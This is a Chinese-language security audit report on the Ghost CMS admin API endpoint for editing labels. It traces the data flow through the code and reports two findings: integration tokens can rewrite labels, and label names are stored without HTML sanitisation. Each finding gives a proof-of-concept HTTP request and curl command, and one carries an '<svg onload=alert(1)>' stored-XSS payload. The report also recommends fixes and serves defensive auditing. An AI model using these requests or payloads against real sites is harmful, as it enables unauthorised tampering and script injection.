# 接口审计报告

## 1. 审计入口
- 审计函数：`api.labels.edit`
- 路由/URL：`PUT /ghost/api/admin/labels/:id`
- 文件位置：[routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js#L184)
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 路径参数 | `id` | `req.params.id` | string | 是 | label 主键 |
| 请求头 | `Authorization` | 管理 API 鉴权链 | `Ghost <jwt>` | 是 | integration token 允许 `PUT` |
| Cookie | `ghost-admin-api-session` | session 鉴权 | Cookie | 是 | 后台会话 |
| Body | `labels[0].name` | JSON Body | string | 是 | 新标签名 |
| Body | `labels[0].slug` | JSON Body | string | 是 | 可选 |
| 查询参数 | `include` | `req.query.include` | string | 是 | 仅允许 `count.members` |

## 3. 数据流分析
1. 路由在 [routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js#L184) 注册为 `PUT /ghost/api/admin/labels/:id`。
2. `tokenPermissionCheck` 允许 integration token 调用此接口。
3. 输入结构通过 [json-schema.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/utils/validators/utils/json-schema.js#L10) 进入 `@tryghost/admin-api-schema`。
4. 控制器 [labels.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/labels.js#L102) 调用 `models.Label.edit(frame.data.labels[0], frame.options)`。
5. `Label.onSaving()` 会对 `name` 做 trim，并在 slug 变化或缺失时重新生成 slug，见 [label.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/models/label.js#L42)。
6. 若模型内容发生变化，控制器会在 [labels.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/labels.js#L129) 设置 `X-Cache-Invalidate: /*`，触发全站缓存失效。

## 4. 漏洞列表

### 漏洞 1: integration token 可修改标签并影响 newsletter/links/notifications 相关分段语义
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  label 不只是简单元数据，它是 member segmentation 的基础原语。integration token 被允许调用 `PUT /labels/:id`，攻击者可借此重命名或重写 slug，使依赖标签的 newsletter 受众、links 归类和通知运营语义发生变化。
- 漏洞触发数据流：
  `PUT /ghost/api/admin/labels/:id`
  -> `mw.authAdminApi`
  -> `tokenPermissionCheck(allow labels PUT)`
  -> `api.labels.edit`
  -> `models.Label.edit`
  -> `Label.onSaving(trim/generateSlug)`
  -> `X-Cache-Invalidate: /*`
- 漏洞触发 URL 参数构造：
```http
PUT /ghost/api/admin/labels/6645f31c9c8d3a0012345678 HTTP/1.1
Host: target
Authorization: Ghost <valid-integration-token>
Content-Type: application/json

{
  "labels": [
    {
      "name": "former-vips"
    }
  ]
}
```
- 漏洞利用脚本或命令行：
```bash
curl 'https://target/ghost/api/admin/labels/6645f31c9c8d3a0012345678' \
  -X PUT \
  -H 'Authorization: Ghost <valid-integration-token>' \
  -H 'Content-Type: application/json' \
  --data '{"labels":[{"name":"former-vips"}]}'
```
- 影响：
  可修改分段语义，干扰运营、统计与自动化逻辑。
- 利用前提：
  需要有效 integration token。
- 现有防护：
  后台鉴权、schema 校验、slug 规范化。
- 修复建议：
  将 label 写权限从 integration token 默认能力中拆出。

### 漏洞 2: 标签名属于持久化内容注入源
- 结论：待验证
- 漏洞等级：低
- 漏洞原理：
  更新接口与创建接口一样允许持久化任意标签名，且未做 HTML 清洗。如果后续某个 newsletter、notifications 或管理界面组件对 label 名称做危险渲染，就会成为存储型注入的更新入口。
- 漏洞触发数据流：
  `PUT /ghost/api/admin/labels/:id`
  -> `api.labels.edit`
  -> `models.Label.edit`
  -> 标签名更新持久化
  -> 下游 UI / newsletter / notifications / links 消费
- 漏洞触发 URL 参数构造：
```http
PUT /ghost/api/admin/labels/6645f31c9c8d3a0012345678 HTTP/1.1
Host: target
Cookie: ghost-admin-api-session=<valid-session>
Content-Type: application/json

{
  "labels": [
    {
      "name": "<svg onload=alert(1)>"
    }
  ]
}
```
- 漏洞利用脚本或命令行：
```bash
curl 'https://target/ghost/api/admin/labels/6645f31c9c8d3a0012345678' \
  -X PUT \
  -H 'Cookie: ghost-admin-api-session=<valid-session>' \
  -H 'Content-Type: application/json' \
  --data '{"labels":[{"name":"<svg onload=alert(1)>"}]}'
```
- 影响：
  取决于下游是否存在未转义渲染，最坏可演变为存储型 XSS。
- 利用前提：
  需要存在危险消费点。
- 现有防护：
  当前接口层未见针对 HTML 的过滤。
- 修复建议：
  重点审计所有消费 label 名称的渲染点，并统一 escape。

## 5. 待验证点
- 需要确认 `X-Cache-Invalidate: /*` 在高频 label 更新下是否会带来额外可用性影响。

## 6. 结论
这个更新接口的主要风险在于 integration token 具备修改分段原语的能力，同时标签名又是潜在的持久化内容注入源。
